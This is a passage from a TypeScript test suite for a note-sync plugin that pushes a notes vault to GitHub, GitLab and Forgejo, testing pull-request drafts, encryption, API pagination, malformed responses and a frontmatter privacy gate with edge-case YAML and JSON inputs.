			expect(evaluatePrivacyGate('n.md', "---\n'priv''ate': true\n---\nSecret", gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n"unterminated: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n"private": true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n"ns:tag": "ok"\n---\nPublic', gate).allowed).toBe(true);
		}

		// 35B-M1: undoing a rename in PR mode deletes B.md and restores A.md on the draft branch
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			const aSha = await p.seedRemoteFile('main', 'A.md', '# Original A\n', 'c-1');
			await v.writeBinary('Notes/B.md', utf8ToBytes('# Original A\n'));
			const { mapping, target } = makeMapping();
			target.branchMode = 'pull-request';
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'c-1',
				lastSyncedAt: '2026-12-24T16:00:00Z',
				lastError: null,
				files: {
					'A.md': {
						path: 'A.md',
						localBlobSha: aSha,
						remoteBlobSha: aSha,
						baseBlobSha: aSha,
						lastSyncedAt: '2026-12-24T16:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			const s1 = await eng.executeSync(mapping, target);
			expect(s1.status).toBe('synced');
			expect(p.branches.get('gitweave/sync-notes')?.files.has('B.md')).toBe(true);
			expect(p.branches.get('gitweave/sync-notes')?.files.has('A.md')).toBe(false);
			expect(d.targetStates[target.id]?.draftBranches?.['gitweave/sync-notes']?.['A.md']?.deleted).toBe(true);

			// Undo rename locally: B.md -> A.md
			await v.renameFile('Notes/B.md', 'Notes/A.md');
			const dryAfterUndo = await eng.computeDryRun(mapping, target);
			expect(dryAfterUndo.hasPendingDraftWork).toBe(true);
			const s2 = await eng.executeSync(mapping, target);
			expect(s2.status).toBe('synced');
			expect(p.branches.get('gitweave/sync-notes')?.files.has('B.md')).toBe(false);
			expect(p.branches.get('gitweave/sync-notes')?.files.has('A.md')).toBe(true);
			expect(bytesToUtf8(p.branches.get('gitweave/sync-notes')!.files.get('A.md')!.bytes)).toBe('# Original A\n');
		}

		// 35B-M2: E2EE + PR-mode baseline advances cleanly after PR merge for both text and binary files
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/secret.md', utf8ToBytes('# Encrypted note\n'));
			await v.writeBinary('Notes/pic.png', new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x00, 0x01]));
			const p = new MockProvider();
			const { mapping, target } = makeMapping();
			target.branchMode = 'pull-request';
			mapping.encryption = { ...DEFAULT_ENCRYPTION, enabled: true };
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve('strong-passphrase-35'),
			});
			const s1 = await eng.executeSync(mapping, target);
			expect(s1.status).toBe('synced');
			// Simulate PR merge onto main (moving exact encrypted blobs onto main and deleting draft branch)
			const draft = p.branches.get('gitweave/sync-notes')!;
			p.branches.set('main', { commitSha: 'merge-1', files: new Map(draft.files) });
			p.branches.delete('gitweave/sync-notes');

			const dryMerged = await eng.computeDryRun(mapping, target);
			expect(dryMerged.plan.operations.every((o) => o.kind === 'unchanged')).toBe(true);
			const s2 = await eng.executeSync(mapping, target);
			expect(s2.status).toBe('noop');
			expect(d.targetStates[target.id]?.files['secret.md']).toBeDefined();
			expect(d.targetStates[target.id]?.files['pic.png']).toBeDefined();

			// Edit text note and delete binary file right after merge -> clean push-update and push-delete
			await v.writeBinary('Notes/secret.md', utf8ToBytes('# Encrypted note v2\n'));
			await v.trashFile('Notes/pic.png');
			const dryNext = await eng.computeDryRun(mapping, target);
			expect(dryNext.plan.operations.find((o) => o.path === 'secret.md')?.kind).toBe('push-update');
			expect(dryNext.plan.operations.find((o) => o.path === 'pic.png')?.kind).toBe('push-delete');
		}

		// 35B-L1, 35B-L2, 35B-L3: pending-PR clears after manual merge (behind), DryRun detects pending PR, and 100755 survives draft delete+recreate
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			const shSha = await p.seedRemoteFile('main', 'run.sh', '#!/bin/sh\necho v1\n', 'c-1', '100755');
			await p.seedRemoteFile('gitweave/sync-notes', 'run.sh', '#!/bin/sh\necho v1\n', 'd-old', '100755');
			await v.writeBinary('Notes/run.sh', utf8ToBytes('#!/bin/sh\necho v1\n'));
			const { mapping, target } = makeMapping();
			target.branchMode = 'pull-request';
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'c-1',
				lastSyncedAt: '2026-12-24T16:00:00Z',
				lastError: null,
				pendingPrBranches: ['gitweave/sync-notes'],
				files: {
					'run.sh': {
						path: 'run.sh',
						localBlobSha: shSha,
						remoteBlobSha: shSha,
						baseBlobSha: shSha,
						lastSyncedAt: '2026-12-24T16:00:00Z',
						encrypted: false,
					},
				},
			};
			p.compareResult = { status: 'behind', commits: [], truncated: false };
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			const dryPending = await eng.computeDryRun(mapping, target);
			expect(dryPending.hasPendingDraftWork).toBe(true);
			const resBehind = await eng.executeSync(mapping, target);
			expect(resBehind.status).toBe('noop');
			expect(p.prCallCount).toBe(0);
			expect(d.targetStates[target.id]?.pendingPrBranches).toBeUndefined();

			// 35B-L3: delete run.sh on draft branch, then recreate with edit -> preserves 100755 from base branch
			p.compareResult = undefined;
			await v.trashFile('Notes/run.sh');
			const delRes = await eng.executeSync(mapping, target);
			expect(delRes.status).toBe('synced');
			expect(p.branches.get('gitweave/sync-notes')?.files.has('run.sh')).toBe(false);
			await v.writeBinary('Notes/run.sh', utf8ToBytes('#!/bin/sh\necho v2\n'));
			const recreateRes = await eng.executeSync(mapping, target);
			expect(recreateRes.status).toBe('synced');
			const lastCommit = p.commitCalls[p.commitCalls.length - 1];
			expect(lastCommit?.changes.find((c) => c.path === 'run.sh')?.mode).toBe('100755');
		}

		// 35C-L1 & 35C-L5: GitLab paginated MR lookup past 100 fork MRs and non-array 200 tree rejection
		{
			let postCalled = false;
			const gl = new GitLabProvider({
				apiBaseUrl: 'https://gitlab.com/api/v4',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					const page = new URL(req.url).searchParams.get('page');
					if ((req.method ?? 'GET') === 'GET' && req.url.includes('/merge_requests?') && page === '1') {
						const forks = Array.from({ length: 100 }, (_, idx) => ({
							iid: idx + 1,
							web_url: `https://gitlab.com/posido/vault/-/merge_requests/${idx + 1}`,
							title: `Fork ${idx}`,
							source_branch: 'gitweave/sync-notes',
							source_project_id: 900 + idx,
							target_project_id: 1,
						}));
						return Promise.resolve(jsonResponse(200, forks, { 'x-next-page': '2' }));
					}
					if ((req.method ?? 'GET') === 'GET' && req.url.includes('/merge_requests?') && page === '2') {
						return Promise.resolve(
							jsonResponse(
								200,
								[
									{
										iid: 101,
										web_url: 'https://gitlab.com/posido/vault/-/merge_requests/101',
										title: 'Own MR',
										source_branch: 'gitweave/sync-notes',
										source_project_id: 1,
										target_project_id: 1,
									},
								],
								{ 'x-next-page': '' },
							),
						);
					}
					if (req.method === 'PUT' && req.url.endsWith('/merge_requests/101')) {
						return Promise.resolve(
							jsonResponse(200, {
								iid: 101,
								web_url: 'https://gitlab.com/posido/vault/-/merge_requests/101',
								title: 'Updated MR',
								source_branch: 'gitweave/sync-notes',
								source_project_id: 1,
								target_project_id: 1,
							}),
						);
					}
					if (req.method === 'POST' && req.url.endsWith('/merge_requests')) {
						postCalled = true;
						return Promise.reject(new Error('Should not POST when own MR exists on page 2'));
					}
					if (req.url.includes('/repository/branches/broken')) {
						return Promise.resolve(jsonResponse(200, { name: 'broken', commit: { id: 'c-broken' } }));
					}
					if (req.url.includes('/repository/tree?ref=c-broken')) {
						return Promise.resolve({ status: 200, headers: {}, text: '', json: undefined, arrayBuffer: new ArrayBuffer(0) });
					}
					return Promise.reject(new Error(`Unexpected GitLab request: ${req.method} ${req.url}`));
				},
				sleep: noSleep,
			});
			const mr = await gl.ensurePullRequest({
				owner: 'posido',
				repo: 'vault',
				headBranch: 'gitweave/sync-notes',
				baseBranch: 'main',
				title: 'Updated MR',
				body: 'Body',
			});
			expect(mr.number).toBe(101);
			expect(mr.created).toBe(false);
			expect(postCalled).toBe(false);
			await expect(gl.getBranchHeadTree('posido', 'vault', 'broken')).rejects.toThrow(/non-array repository tree/i);
		}

		// 35C-L2 & 35C-L3: GitHub same-repo PR filter and paginated commit files (>100 files)
		{
			let patchedNumber = 0;
			const gh = new GitHubProvider({
				apiBaseUrl: 'https://api.github.com',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					const page = new URL(req.url).searchParams.get('page');
					if ((req.method ?? 'GET') === 'GET' && req.url.includes('/pulls?')) {
						return Promise.resolve(
							jsonResponse(200, [
								{
									number: 10,
									html_url: 'https://github.com/org/vault/pull/10',
									title: 'Same-org fork PR',
									head: { ref: 'gitweave/sync-notes', repo: { id: 999 } },
									base: { ref: 'main', repo: { id: 1 } },
								},
								{
									number: 11,
									html_url: 'https://github.com/org/vault/pull/11',
									title: 'Own PR',
									head: { ref: 'gitweave/sync-notes', repo: { id: 1 } },
									base: { ref: 'main', repo: { id: 1 } },
								},
							]),
						);
					}
					if (req.method === 'PATCH' && req.url.endsWith('/pulls/11')) {
						patchedNumber = 11;
						return Promise.resolve(
							jsonResponse(200, {
								number: 11,
								html_url: 'https://github.com/org/vault/pull/11',
								title: 'Updated Own PR',
								head: { ref: 'gitweave/sync-notes', repo: { id: 1 } },
								base: { ref: 'main', repo: { id: 1 } },
							}),
						);
					}
					if (req.url.includes('/commits?sha=main')) {
						return Promise.resolve(
							jsonResponse(200, [
								{ sha: 'big-c1', html_url: 'https://github.com/org/vault/commit/big-c1', commit: { message: 'Bulk' } },
							]),
						);
					}
					if (req.url.includes('/commits/big-c1?') && page === '1') {
						const files = Array.from({ length: 100 }, (_, idx) => ({ filename: `n${idx}.md`, status: 'added' }));
						return Promise.resolve(jsonResponse(200, { sha: 'big-c1', html_url: '', commit: { message: 'Bulk' }, files }));
					}
					if (req.url.includes('/commits/big-c1?') && page === '2') {
						return Promise.resolve(
							jsonResponse(200, {
								sha: 'big-c1',
								html_url: '',
								commit: { message: 'Bulk' },
								files: [
									{ filename: 'n100.md', status: 'added' },
									{ filename: 'n101.md', status: 'added' },
								],
							}),
						);
					}
					return Promise.reject(new Error(`Unexpected GitHub request: ${req.method} ${req.url}`));
				},
				sleep: noSleep,
			});
			const pr = await gh.ensurePullRequest({
				owner: 'org',
				repo: 'vault',
				headBranch: 'gitweave/sync-notes',
				baseBranch: 'main',
				title: 'Updated Own PR',
				body: 'Body',
			});
			expect(pr.number).toBe(11);
			expect(pr.created).toBe(false);
			expect(patchedNumber).toBe(11);
			const commits = await gh.listRecentBranchCommits('org', 'vault', 'main');
			expect(commits[0]?.files).toHaveLength(102);
		}

		// 35C-L4 & Forgejo malformed tree guard: Forgejo filters sinceIso on committer.date and rejects empty 200 tree body
		{
			const fj = new ForgejoProvider({
				apiBaseUrl: 'https://git.example.com/api/v1',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/commits?')) {
						return Promise.resolve(
							jsonResponse(200, [
								{
									sha: 'rebased-1',
									html_url: 'https://git.example.com/posido/vault/commit/rebased-1',
									commit: {
										message: 'Rebased today',
										author: { name: 'posido', date: '2026-11-01T00:00:00Z' },
										committer: { name: 'posido', date: '2026-12-24T12:00:00Z' },
									},
									files: [{ filename: 'rebased.md', status: 'added' }],
								},
							]),
						);
					}
					if (req.url.includes('/branches/broken')) {
						return Promise.resolve(jsonResponse(200, { name: 'broken', commit: { id: 'c-bad' } }));
					}
					if (req.url.includes('/git/trees/c-bad')) {
						return Promise.resolve(jsonResponse(200, {}));
					}
					return Promise.reject(new Error(`Unexpected Forgejo request: ${req.method} ${req.url}`));
				},
				sleep: noSleep,
			});
			const commits = await fj.listRecentBranchCommits('posido', 'vault', 'main', {
				sinceIso: '2026-12-20T00:00:00Z',
			});
			expect(commits).toHaveLength(1);
			expect(commits[0]?.sha).toBe('rebased-1');
			await expect(fj.getBranchHeadTree('posido', 'vault', 'broken')).rejects.toThrow(/malformed repository tree/i);
		}
	});

	it('Round-36 36A/36B/36C: persists promoted draft baselines across post-merge delete/edit, consumes stale draft records in direct mode, blocks duplicate normalized gate keys, and enforces Forgejo total_count & GitHub branchCreated', async () => {
		// 36B-F2 Scenario A: PR merge of new note -> local delete before first post-merge sync -> Sync 1 push-delete -> Sync 2 stays noop (never resurrects)
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/new.md', utf8ToBytes('# Brand new\n'));
			const p = new MockProvider();
			const { mapping, target } = makeMapping();
			target.branchMode = 'pull-request';
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			const s1 = await eng.executeSync(mapping, target);
			expect(s1.status).toBe('synced');
			const draft = p.branches.get('gitweave/sync-notes')!;
			p.branches.set('main', { commitSha: 'merge-a', files: new Map(draft.files) });
			p.branches.delete('gitweave/sync-notes');

			// Delete locally BEFORE any post-merge sync
			await v.trashFile('Notes/new.md');
			const delSync1 = await eng.executeSync(mapping, target);
			expect(delSync1.status).toBe('synced');
			expect(v.fileExists('Notes/new.md')).toBe(false);
			expect(d.targetStates[target.id]?.files['new.md']).toBeDefined();
			expect(p.branches.get('gitweave/sync-notes')?.files.has('new.md')).toBe(false);

			// Sync 2 must NOT resurrect new.md via pull-create or restore it on the draft branch
			const delSync2 = await eng.executeSync(mapping, target);
			expect(delSync2.status).toBe('noop');
			expect(v.fileExists('Notes/new.md')).toBe(false);
			expect(p.branches.get('gitweave/sync-notes')?.files.has('new.md')).toBe(false);
		}

		// 36B-F2 Scenario B: PR merge of new E2EE text + binary -> local edit before sync -> Sync 1 push-update -> Sync 2 noop (no false conflict)
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/e2ee.md', utf8ToBytes('# V1\n'));
			await v.writeBinary('Notes/img.bin', new Uint8Array([0x01, 0x02, 0x03, 0x04]));
			const p = new MockProvider();
			const { mapping, target } = makeMapping();
			target.branchMode = 'pull-request';
			mapping.encryption = { ...DEFAULT_ENCRYPTION, enabled: true };
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve('pass-round-36'),
			});
			const s1 = await eng.executeSync(mapping, target);
			expect(s1.status).toBe('synced');
			const draft = p.branches.get('gitweave/sync-notes')!;
			p.branches.set('main', { commitSha: 'merge-b', files: new Map(draft.files) });
			p.branches.delete('gitweave/sync-notes');

			// Edit both locally BEFORE any post-merge sync
			await v.writeBinary('Notes/e2ee.md', utf8ToBytes('# V2\n'));
			await v.writeBinary('Notes/img.bin', new Uint8Array([0x05, 0x06, 0x07, 0x08]));
			const editSync1 = await eng.executeSync(mapping, target);
			expect(editSync1.status).toBe('synced');
			expect(d.targetStates[target.id]?.files['e2ee.md']).toBeDefined();
			expect(d.targetStates[target.id]?.files['img.bin']).toBeDefined();

			// Sync 2 must stay noop with zero false conflicts
			const editSync2 = await eng.executeSync(mapping, target);
			expect(editSync2.status).toBe('noop');
		}

		// 36B-F3: stale draft record after switching to direct mode must NOT override newer baseline when teammate reverts main to r1
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/doc.md', utf8ToBytes('# R1\n'));
			const p = new MockProvider();
			const { mapping, target } = makeMapping();
			target.branchMode = 'pull-request';
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
			});
			const prSync = await eng.executeSync(mapping, target);
			expect(prSync.status).toBe('synced');
			const draft = p.branches.get('gitweave/sync-notes')!;
			p.branches.set('main', { commitSha: 'merge-r1', files: new Map(draft.files) });

			// Switch to direct mode and push R2
			target.branchMode = 'direct';
			await v.writeBinary('Notes/doc.md', utf8ToBytes('# R2\n'));
			const directSync = await eng.executeSync(mapping, target);
			expect(directSync.status).toBe('synced');
			expect(d.targetStates[target.id]?.draftBranches).toBeUndefined();

			// Teammate reverts main back to R1 -> planner MUST plan pull-update (not push-update!)
			await p.seedRemoteFile('main', 'doc.md', '# R1\n', 'revert-r1');
			const dryRevert = await eng.computeDryRun(mapping, target);
			expect(dryRevert.plan.operations.find((o) => o.path === 'doc.md')?.kind).toBe('pull-update');
		}

		// 36A-Low-1: duplicate normalized privacy/exclude/publish keys in YAML and JSON frontmatter fail closed
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true };
			expect(evaluatePrivacyGate('n.md', '---\nPrivate: true\nprivate: false\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n"private": true\nprivate: false\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nSync: false\nsync: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nPublish: false\npublish: true\n---\nDraft', { ...gate, requirePublishFrontmatter: true }).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n{"private": true, "private": false}\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n{"Private": true, "private": false}\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n{"priv\\u0061te": true, "private": false}\n---\nSecret', gate).allowed).toBe(false);
			// Unrelated duplicate non-gate key does not block normal public note
			expect(evaluatePrivacyGate('n.md', '---\nTitle: A\ntitle: B\n---\nPublic', gate).allowed).toBe(true);
		}

		// 36C-N1 & 36C-N2: Forgejo contradictory total_count throws and GitHub empty-repo 2-file bootstrap returns branchCreated=true
		{
			const fj = new ForgejoProvider({
				apiBaseUrl: 'https://git.example.com/api/v1',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/branches/main')) {
						return Promise.resolve(jsonResponse(200, { name: 'main', commit: { id: 'c1' } }));
					}
					if (req.url.includes('/git/trees/c1')) {
						return Promise.resolve(jsonResponse(200, { sha: 't1', total_count: 50, truncated: false, tree: [] }));
					}
					return Promise.reject(new Error(`Unexpected Forgejo call: ${req.url}`));
				},
				sleep: noSleep,
			});
			await expect(fj.getBranchHeadTree('posido', 'vault', 'main')).rejects.toThrow(/incomplete repository tree/i);

			const gh = new GitHubProvider({
				apiBaseUrl: 'https://api.github.com',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					if (req.method === 'PUT' && req.url.includes('/contents/a.md')) {
						return Promise.resolve(jsonResponse(201, { commit: { sha: 'boot-c1', tree: { sha: 'boot-t1' } } }));
					}
					if (req.method === 'POST' && req.url.endsWith('/git/blobs')) {
						return Promise.resolve(jsonResponse(201, { sha: 'blob-b' }));
					}
					if (req.method === 'POST' && req.url.endsWith('/git/trees')) {
						return Promise.resolve(jsonResponse(201, { sha: 'tree-2' }));
					}
					if (req.method === 'POST' && req.url.endsWith('/git/commits')) {
						return Promise.resolve(jsonResponse(201, { sha: 'commit-2' }));
					}
					if (req.method === 'GET' && req.url.includes('/git/ref/heads/main')) {
						return Promise.resolve(jsonResponse(200, { ref: 'refs/heads/main', object: { sha: 'boot-c1' } }));
					}
					if (req.method === 'PATCH' && req.url.includes('/git/refs/heads/main')) {
						return Promise.resolve(jsonResponse(200, { ref: 'refs/heads/main', object: { sha: 'commit-2' } }));
					}
					return Promise.reject(new Error(`Unexpected GitHub call: ${req.method} ${req.url}`));
				},
				sleep: noSleep,
			});
			const commitRes = await gh.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: null,
				baseTreeSha: null,
				message: 'Initial two files',
				changes: [
					{ operation: 'create', path: 'a.md', content: utf8ToBytes('A') },
					{ operation: 'create', path: 'b.md', content: utf8ToBytes('B') },
				],
			});
			expect(commitRes.branchCreated).toBe(true);
		}
	});

	it('Round-37 37A/37B/37C: hardens inconsistent YAML indent, JSON complex values, unclosed frontmatter, empty paired %%private%%, scoped blank-line collapse, and Forgejo/GitHub readBlob size verification', async () => {
		// 37A-M1: inconsistent YAML indentation (dedent or indented key under scalar) fails closed while valid nested maps stay allowed
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true };
			expect(evaluatePrivacyGate('n.md', '---\n  title: Diary\nprivate: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\ntitle: Diary\n  private: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nmetadata:\n  private: true\n---\nPublic', gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', '---\ndescription: first line\n  continuation line\n---\nPublic', gate).allowed).toBe(true);
		}

		// 37A-L1: JSON frontmatter non-primitive values on privacy/exclude keys fail closed
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true };
			expect(evaluatePrivacyGate('n.md', '---\n{"private": [true]}\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n{"sync": {"enabled": false}}\n---\nSecret', gate).allowed).toBe(false);
		}

		// 37A-L2: unclosed frontmatter containing privacy/publish/exclude keys fails closed while leading thematic breaks stay allowed
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true };
			expect(evaluatePrivacyGate('n.md', '---\nprivate: true\n\nSecret body', gate).allowed).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\nshare: false\nSecret', { ...gate, excludeFrontmatterKey: 'share' }).allowed,
			).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n\n# Heading after thematic break\nBody', gate).allowed).toBe(true);
		}

		// 37A-L3 & 37A-L4: empty paired %%private%% fails closed; stripping private block preserves double blank lines inside unrelated code blocks
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true, stripPrivateBlocks: true };
			expect(evaluatePrivacyGate('n.md', '%%private%%\nsecret\n%%/private%%', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', 'Public\n%%private   %%\nAfter', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', 'Public\n%%/private%%\nAfter', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', 'Use `%%/private%%` in docs only.', gate).allowed).toBe(true);

			const pyNote = [
				'# Note',
				'',
				'%%private',
				'SECRET',
				'%%',
				'',
				'```python',
				'def a():',
				'    pass',
				'',
				'',
				'def b():',
				'    pass',
				'```',
			].join('\n');
			const pyRes = evaluatePrivacyGate('py.md', pyNote, gate);
			expect(pyRes.allowed).toBe(true);
			expect(pyRes.strippedBlockCount).toBe(1);
			expect(pyRes.transformedContent).toContain('# Note\n\n```python');
			expect(pyRes.transformedContent).toContain('    pass\n\n\ndef b():');
		}

		// 37C-H1: Forgejo and GitHub readBlob verify declared byte size and reject omitted/truncated content
		{
			const fj = new ForgejoProvider({
				apiBaseUrl: 'https://git.example.com/api/v1',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					if (req.url.endsWith('/git/blobs/bigblob')) {
						return Promise.resolve(jsonResponse(200, { sha: 'bigblob', size: 15_728_640, content: '', encoding: 'base64' }));
					}
					if (req.url.endsWith('/git/blobs/emptyblob')) {
						return Promise.resolve(jsonResponse(200, { sha: 'emptyblob', size: 0, content: '', encoding: 'base64' }));
					}
					if (req.url.endsWith('/git/blobs/okblob')) {
						return Promise.resolve(jsonResponse(200, { sha: 'okblob', size: 5, content: 'aGVsbG8=', encoding: 'base64' }));
					}
					return Promise.reject(new Error(`Unexpected Forgejo call: ${req.url}`));
				},
				sleep: noSleep,
			});
			await expect(fj.readBlob('posido', 'vault', 'bigblob')).rejects.toThrow(/incomplete content/i);
			expect((await fj.readBlob('posido', 'vault', 'emptyblob')).byteLength).toBe(0);
			expect(bytesToUtf8(await fj.readBlob('posido', 'vault', 'okblob'))).toBe('hello');

			const gh = new GitHubProvider({
				apiBaseUrl: 'https://api.github.com',
				token: 'tok',
				transport: (req: RequestUrlParam) => {
					if (req.url.endsWith('/git/blobs/badgh')) {
						return Promise.resolve(jsonResponse(200, { sha: 'badgh', size: 100, content: '', encoding: 'base64' }));
					}
					if (req.url.endsWith('/git/blobs/okgh')) {
						return Promise.resolve(jsonResponse(200, { sha: 'okgh', size: 5, content: 'aGVsbG8=', encoding: 'base64' }));
					}
					return Promise.reject(new Error(`Unexpected GitHub call: ${req.url}`));
				},
				sleep: noSleep,
			});
			await expect(gh.readBlob('posido', 'vault', 'badgh')).rejects.toThrow(/incomplete content/i);
			expect(bytesToUtf8(await gh.readBlob('posido', 'vault', 'okgh'))).toBe('hello');
		}
	});

	it('Round-38 38A1/38A2/38B: hardens YAML sequences/flow/quotes, unclosed/stray markers, unique healed target IDs, markdown transforms, one-way reconciler reasons, and empty-file diff hunks', () => {
		// 38A1-1..6: frontmatter-gate YAML sequences, strict block openers, multi-line flow/quoted values, unclosed gate keys, stray markers
		{
			const gate = { ...DEFAULT_PRIVACY_GATE, enabled: true, stripPrivateBlocks: true };

			// 38A1-1: valid zero-indented YAML sequence of mappings allowed; two thematic breaks with bullet list allowed; top-level sequence mapping rejected
			const validSeqMap = '---\nauthors:\n- name: Alice\n  role: editor\n---\nPublic';
			expect(evaluatePrivacyGate('n.md', validSeqMap, gate).allowed).toBe(true);
			const twoThematicBreaks = '---\n\n# Shopping list\n\n- Apples\n- Bananas\n\n---\nBody';
			expect(evaluatePrivacyGate('n.md', twoThematicBreaks, gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', '---\n- private: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nrating: -5\n- name: Alice\n---\nSecret', gate).allowed).toBe(false);

			// 38A1-2: scalar values starting with -, *, >, |, !, & do not allow nested children
			expect(evaluatePrivacyGate('n.md', '---\nrating: -5\n  private: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\ntitle: *Draft*\n  private: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\ntitle: >90% done\n  private: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\ndesc: |\n  private: true\n---\nPublic block scalar', gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', '---\ndesc: |-\n- private: true\n---\nMalformed seq after block scalar', gate).allowed).toBe(false);

			// 38A1-3: valid multi-line flow collections and quoted strings allowed; unclosed flow/quote and plain scalars stay safe
			const multiFlowArr = '---\naliases: [\n  "Project: Alpha",\n  "Alpha"\n  ]\n---\nPublic';
			expect(evaluatePrivacyGate('n.md', multiFlowArr, gate).allowed).toBe(true);
			const multiFlowObj = '---\nmeta: {\n  a: 1\n}\n---\nPublic';
			expect(evaluatePrivacyGate('n.md', multiFlowObj, gate).allowed).toBe(true);
			const multiQuoted = '---\nsummary: "First line:\n  second: line"\n---\nPublic';
			expect(evaluatePrivacyGate('n.md', multiQuoted, gate).allowed).toBe(true);
			const plainApostropheBracket = "---\ntitle: John's [Draft\n---\nPublic";
			expect(evaluatePrivacyGate('n.md', plainApostropheBracket, gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', '---\naliases: [\n  "unclosed"\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\ntitle: "unclosed\nprivate: true\n---\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\nprivate: [\n  true\n]\n---\nSecret', gate).allowed).toBe(false);

			// 38A1-4: unclosed frontmatter detects later JSON keys, flow keys, and non-ASCII/spaced custom exclude keys
			expect(evaluatePrivacyGate('n.md', '---\n{"title": "x", "private": true}\nSecret', gate).allowed).toBe(false);
			expect(evaluatePrivacyGate('n.md', '---\n{title: x, private: true}\nSecret', gate).allowed).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\nveröffentlichen: false\nSecret', {
					...gate,
					excludeFrontmatterKey: 'veröffentlichen',
				}).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ndo sync: false\nSecret', {
					...gate,
					excludeFrontmatterKey: 'do sync',
				}).allowed,
			).toBe(false);

			// 38A1-5 & 38A1-6: stray %%/private%% after unmatched backtick and stray/nested HTML private markers fail closed
			const strayObsAfterBacktick = '%%private\n100 %% of the ` budget is secret\n%%/private%%';
